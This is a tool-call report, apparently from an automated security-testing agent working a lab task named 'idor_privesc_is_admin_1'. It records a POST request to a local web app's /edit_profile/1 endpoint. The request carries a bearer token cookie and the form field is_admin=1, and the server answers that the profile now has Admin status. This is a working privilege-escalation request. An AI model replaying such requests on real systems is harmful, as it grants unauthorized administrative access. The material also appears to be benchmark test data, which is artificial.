# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: idor_privesc_is_admin_1
- **Call ID**: 3EQZRQW7WZiu8hg3O5MaIyrAuNO

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
headers: 'Cookie: access_token="Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxIiwiZXhwIjoxNzgwMTE0MzM1fQ.OWcgxL8pExgZd_I1sn4rniWLwEQoQVj16CUDL1JeNXk"'
https: auto
method: POST
post-params: name=demo&is_admin=1
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32814/edit_profile/1
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32814/edit_profile/1)
[info] request packet (425 bytes):
POST /edit_profile/1 HTTP/1.1
Host: 127.0.0.1:32814
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Cookie: access_token="Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxIiwiZXhwIjoxNzgwMTE0MzM1fQ.OWcgxL8pExgZd_I1sn4rniWLwEQoQVj16CUDL1JeNXk"
Content-Length: 20

name=demo&is_admin=1
[info] remote 127.0.0.1:32814 is open
[info] dns: 150ns, connect: 147.443µs, server: 10.706818ms, total: 11.178855ms
[info] response: HTTP/1.1 200 OK (body size: 1503)
[info] request packet [size:425] saved to /home/djx/yakit-projects/temp/http-request-1892149041.txt
[info] response packet [size:1638] saved to /home/djx/yakit-projects/temp/http-response-1789748945.txt
[info] response packet (1638 bytes):
HTTP/1.1 200 OK
date: Sat, 30 May 2026 03:45:45 GMT
server: uvicorn
content-type: text/html; charset=utf-8
Content-Length: 1503

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="https://stackpath.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css">
    <title>Edit Profile</title>
    <style>
        body {
            display: flex;
        }
        .nav {
            width: 200px;
        }
        .content {
            flex-grow: 1;
            padding: 20px;
        }
    </style>
</head>
<body>
    <div class="nav flex-column nav-pills" aria-orientation="vertical">
        
        <a class="nav-link" href="/company/1/jobs">View Jobs</a>
        <a class="nav-link" href="/edit_profile/1">Edit Profile</a>
        

    </div>
    <div class="content">
        
<h2>Edit Profile</h2>

<div class="alert alert-success" role="alert">
    Profile updated successfully
</div>

<form method="post" action="/edit_profile/1">
    <div class="form-group">
        <label for="name">Company Name</label>
        <input type="text" class="form-control" id="name" name="name" value="demo" required>
    </div>
    <div class="form-group">
        <label for="is_admin">Admin Status</label>
        <select class="form-control" id="is_admin" name="is_admin" >
            <option value="0" >Regular</option>
            <option value="1" selected>Admin</option>
        </select>
    </div>
    <button type="submit" class="btn btn-primary">Update Profile</button>
</form>

    </div>
</body>
</html>
``````````

## STDERR

(empty)
